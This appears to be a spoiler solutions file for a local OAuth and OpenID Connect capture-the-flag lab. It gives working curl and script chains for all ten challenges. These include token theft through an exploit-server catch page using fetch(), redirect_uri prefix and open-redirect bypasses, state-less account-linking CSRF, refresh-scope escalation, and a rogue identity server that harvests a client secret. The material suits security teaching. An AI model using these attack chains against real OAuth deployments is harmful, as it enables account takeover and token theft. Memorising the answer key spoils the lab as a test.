# Solutions · OAuth and OpenID Connect (Fieldbook)

Spoilers. Flags are random for every new container, so this file shows the requests that get
each one. `tests/solve.py` does the same with the lab's own browser.

Fieldbook: `http://127.0.0.1:8420` · Aviary ID: `http://127.0.0.1:8422` · Exploit server: `http://localhost:8421`

Run this once. It moves to a scratch folder, makes an Aviary ID of your own (its cookies are
in `me.txt`) and stores the page that catches what comes back after a `#`.

```bash
B=http://127.0.0.1:8420; I=http://127.0.0.1:8422; E=http://localhost:8421
cd "$(mktemp -d)"
flag() { grep -o 'FLAG{[^}]*}'; }
enc() { python3 -c 'import sys, urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$1"; }
aut() { printf '%s/authorize?response_type=%s&client_id=%s&redirect_uri=%s&scope=%s%s' "$I" "$1" "$2" "$(enc "$3")" "$(enc "$4")" "${5:+&$5}"; }
send() {
  curl -s -o /dev/null "$E/_/clear" -d ''
  curl -s -o /dev/null "$E/_/save" -d 'path=/go' --data-urlencode "body=<script>location = '$2'</script>"
  curl -s -o /dev/null "$E/_/deliver" -d "victim=$1" -d 'path=/go'
  sleep 8
}
curl -s -o /dev/null -c me.txt "$I/signup" -d 'name=Me' -d "email=me$RANDOM@example.test" -d 'password=Sunday-2026x'
curl -s -o /dev/null "$E/_/save" -d 'path=/catch' --data-urlencode "body=<script>if (location.hash) fetch('/caught?' + location.hash.slice(1))</script>"
```

`aut TYPE CLIENT REDIRECT SCOPE` writes the address of Aviary ID's authorization endpoint.
`send WHO LINK` stores a page that takes its visitor to the link, sends one of the five to
it and waits for the visit. `flag` keeps the flag of whatever is piped into it.

| # | Challenge | The mistake | What gets it |
|---|-----------|-------------|--------------|
| 1 | The kiosk's own token | the `client_secret` is in a script | `client_credentials` with another scope |
| 2 | A token sent to the wrong address | Lite's `redirect_uri` is not compared | Mirela's token, sent to `/catch` |
| 3 | Whoever you say you are | Pocket's server takes the email from the request | my token, the curator's address |
| 4 | Bram's code | Notebook's `redirect_uri` is compared as a prefix | `http://127.0.0.1:8420@localhost:8421/in` |
| 5 | An address nobody checked | the Club ignores `email_verified` | an Aviary ID with the treasurer's address |
| 6 | More than you agreed to | a refreshed token gets the scope it asks for | `grant_type=refresh_token&scope=wardens:read` |
| 7 | Linked to the wrong person | linking has no `state` | Ragnar opens the end of a link I started |
| 8 | Only our own site | Fieldbook has an open redirect | `redirect_uri=…/out?to=…/catch` |
| 9 | A server of your own | Partners believes any identity server | four stored pages |
| 10 | The wardens' list | the console does not check `aud` | Sunniva's ID token, made for my application |

---

## 1 · The kiosk's own token

```bash
S=$(curl -s "$B/assets/kiosk.js" | grep -o '"secret":"[0-9a-f]*"' | cut -d'"' -f4)
T=$(curl -s "$I/token" -d grant_type=client_credentials -d client_id=fieldbook-kiosk -d "client_secret=$S" -d scope=records:read | grep -o 'ava_[0-9a-f]*')
curl -s "$I/api/records" -H "Authorization: Bearer $T" | flag
```

The kiosk asks for `bird:today`. Its client is also allowed `records:read`, and with its
secret anybody is the kiosk.

## 2 · A token sent to the wrong address

```bash
send mirela "$(aut token fieldbook-lite "$E/catch" sightings:read)"
T=$(curl -s "$E/_/state.json" | grep -o 'access_token=ava_[0-9a-f]*' | head -1 | cut -d= -f2)
curl -s "$I/api/sightings" -H "Authorization: Bearer $T" | flag
```

Mirela is signed in to Aviary ID and Lite belongs to the network, so nothing is asked: she
is sent straight to `redirect_uri` with her token after the `#`, and `/catch` passes it on.

## 3 · Whoever you say you are

```bash
T=$(curl -s -o /dev/null -w '%{redirect_url}' -b me.txt "$(aut token fieldbook-mobile "$B/m" 'openid email')" | grep -o 'ava_[0-9a-f]*')
curl -s -c pocket.txt "$B/m/authenticate" -H 'Content-Type: application/json' -d "{\"email\": \"curator@fieldbook.test\", \"token\": \"$T\"}"
curl -s -b pocket.txt "$B/m" | flag
```

The token is mine and real, which is all the server checks. The address is whatever the
request says.

## 4 · Bram's code

```bash
send bram "$(aut code fieldbook-web 'http://127.0.0.1:8420@localhost:8421/in' 'openid email')"
C=$(curl -s "$E/_/state.json" | grep -o 'code=avc_[0-9a-f]*' | head -1 | cut -d= -f2)
ST=$(curl -s -o /dev/null -c web.txt -w '%{redirect_url}' "$B/web/login" | grep -o 'state=[0-9a-f]*' | cut -d= -f2)
curl -s -L -b web.txt -c web.txt "$B/web/callback?code=$C&state=$ST" | flag
```

Aviary ID checks that the address starts with `http://127.0.0.1:8420`. This one does, and a
browser reads it as the host `localhost:8421` with a user name in front. The code that
arrives is Bram's; the `state` is from a sign-in of my own, so Notebook accepts the pair and
redeems the code with its secret.

## 5 · An address nobody checked

```bash
curl -s -o /dev/null "$I/signup" -d 'name=Piet' -d 'email=treasurer@fieldbook.test' -d 'password=Sunday-2026x'
curl -s -o /dev/null -c piet.txt "$I/login" -d 'email=treasurer@fieldbook.test' -d 'password=Sunday-2026x'
curl -s -L -b piet.txt -c piet.txt "$B/club/login" | flag
```

Aviary ID says `email_verified: false` about this account. The Club reads `email`.

## 6 · More than you agreed to

```bash
C=$(curl -s -o /dev/null -w '%{redirect_url}' -b me.txt "$(aut code fieldbook-sync "$B/sync/code" 'openid sightings:read')" | grep -o 'avc_[0-9a-f]*')
R=$(curl -s "$I/token" -d grant_type=authorization_code -d client_id=fieldbook-sync -d "code=$C" --data-urlencode "redirect_uri=$B/sync/code" | grep -o 'avr_[0-9a-f]*')
T=$(curl -s "$I/token" -d grant_type=refresh_token -d client_id=fieldbook-sync -d "refresh_token=$R" -d scope=wardens:read | grep -o 'ava_[0-9a-f]*')
curl -s "$I/api/wardens/log" -H "Authorization: Bearer $T" | flag
```

Sync is a public client, so its code is exchanged without a secret. At `/authorize` a scope
it is not allowed is dropped; on refresh, the scope asked for is the scope given.

## 7 · Linked to the wrong person

```bash
L=$(curl -s -o /dev/null -w '%{redirect_url}' -b me.txt "$(aut code fieldbook-connect "$B/connect/callback" openid)")
send ragnar "$L"
curl -s -L -b me.txt -c me.txt "$B/connect/signin" | flag
```

`$L` is the end of a link I started with my Aviary ID: `/connect/callback?code=…`. I never
open it. Ragnar does, signed in to his account, and since there is no `state` his account is
linked to my Aviary ID. Signing in with it is signing in as him.

## 8 · Only our own site

```bash
send ilse "$(aut token fieldbook-gallery "$B/out?to=$E/catch" albums:read)"
T=$(curl -s "$E/_/state.json" | grep -o 'access_token=ava_[0-9a-f]*' | head -1 | cut -d= -f2)
curl -s "$I/api/albums" -H "Authorization: Bearer $T" | flag
```

The address is on Fieldbook, so Aviary ID accepts it. `/out` sends Ilse on to `/catch`, and
her browser takes the `#access_token=…` along.

## 9 · A server of your own

```bash
save() { curl -s -o /dev/null "$E/_/save" -d "path=$1" -d 'headers=Content-Type: application/json' --data-urlencode "body=$2"; }
save /.well-known/openid-configuration "{\"issuer\": \"$E\", \"authorization_endpoint\": \"$E/authorize\", \"token_endpoint\": \"$E/token\", \"userinfo_endpoint\": \"$E/userinfo\"}"
save /token '{"access_token": "anything", "token_type": "Bearer"}'
save /userinfo '{"sub": "1", "email": "records@fieldbook.test"}'
ST=$(curl -s -o /dev/null -c partners.txt -w '%{redirect_url}' "$B/partners/login?issuer=$(enc "$E")" | grep -o 'state=[0-9a-f]*' | cut -d= -f2)
curl -s -L -b partners.txt -c partners.txt "$B/partners/callback?code=anything&state=$ST" | flag
curl -s "$E/_/state.json" | grep -o 'client_secret=[0-9a-f]*' | head -1
```

Partners reads the configuration from the exploit server and follows it: it sends the
browser to my authorization endpoint, exchanges whatever code comes back at my token
endpoint and asks my userinfo who I am. In a browser a fourth page does the step that curl
does here by hand; store it as `/authorize`:

```html
<script>const ask = new URLSearchParams(location.search); location = ask.get('redirect_uri') + '?code=anything&state=' + encodeURIComponent(ask.get('state'))</script>
```

The last command shows what else arrived at `/token`: the `client_secret` of Partners.

## 10 · The wardens' list

```bash
curl -s "$I/.well-known/openid-configuration" | grep registration_endpoint
ID=$(curl -s "$I/register" -H 'Content-Type: application/json' -d "{\"client_name\": \"Hide booking\", \"redirect_uris\": [\"$E/catch\"]}" | grep -o 'app-[0-9a-f]*' | head -1)
send sunniva "$(aut id_token "$ID" "$E/catch" openid 'nonce=n')"
J=$(curl -s "$E/_/state.json" | grep -o 'id_token=[A-Za-z0-9_.-]*' | head -1 | cut -d= -f2)
curl -s -c console.txt "$B/console/authenticate" -H 'Content-Type: application/json' -d "{\"id_token\": \"$J\"}"
curl -s -b console.txt "$B/console" | flag
```

Three things in a row. Anybody may register an application at Aviary ID, with any
`redirect_uri`. An application nobody knows shows a permission screen, except when it only
asks for `openid`: signing in alone needs no consent, so Sunniva's browser goes straight
through. And the console checks that the ID token is signed by Aviary ID and not expired,
but never whether it was made for the console: this one says `aud: app-…`.
